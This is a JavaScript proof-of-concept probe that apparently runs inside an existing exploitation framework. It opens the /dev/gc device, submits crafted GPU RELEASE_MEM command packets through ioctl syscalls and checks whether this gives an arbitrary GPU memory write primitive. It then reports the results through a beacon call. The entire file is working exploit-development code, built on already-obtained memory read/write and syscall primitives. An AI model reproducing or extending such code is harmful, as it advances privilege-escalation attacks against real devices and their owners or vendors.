// probe325 — memory write via PACKET3_RELEASE_MEM (0x49), the fence/EOP packet
// the driver relies on. 7-dword form (count=5) placed at dw4..dw10 so the
// forced dw10 lands in data_hi, which is ignored for a 32-bit DATA_SEL=1 write.
//   dw2  = EOP_TCL1|TC|TC_MD|TC_WB actions | EVENT_TYPE(0x14) | EVENT_INDEX(5)
//   data = DATA_SEL(1) = 0x20000000 | INT_SEL(0)
//   addr = 0xf800044000 (ring[0], proven mapped, currently 0xc0023f00)
// Then TC read it back.
//   after=0xdeadbeef -> RELEASE_MEM writes GPU memory: write primitive found
//   after=0xc0023f00 -> the fence write path is blocked in this IB too
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const VA_LO = 0x00044000, VA_HI = 0x000000f8; // 0xf800044000 ring[0]
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, wfr = -2, f1 = -2, closer = -2, fr1 = -2, after = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyread() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function release_write() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0xc0054900); // RELEASE_MEM, count=5 (7 dwords)
  write32(F + 0x08, 0x00238514); // actions | EVENT_TYPE(0x14) | EVENT_INDEX(5)
  write32(F + 0x0c, 0x20000000); // DATA_SEL(1), INT_SEL(0)
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0xdeadbeef); // data_lo
  write32(F + 0x1c, 0x00000000); // forced -> data_hi, ignored for 32-bit
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    copyread();
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  release_write();
  const calls = [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'release' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  copyread();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy1' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  closer = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  fr1 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P325', `fd=${fd}|before=${h(before)}|release=${wfr}|flush=${f1}|close=${closer}|copy1=${fr1}|after=${h(after)}|e${e}`);
}
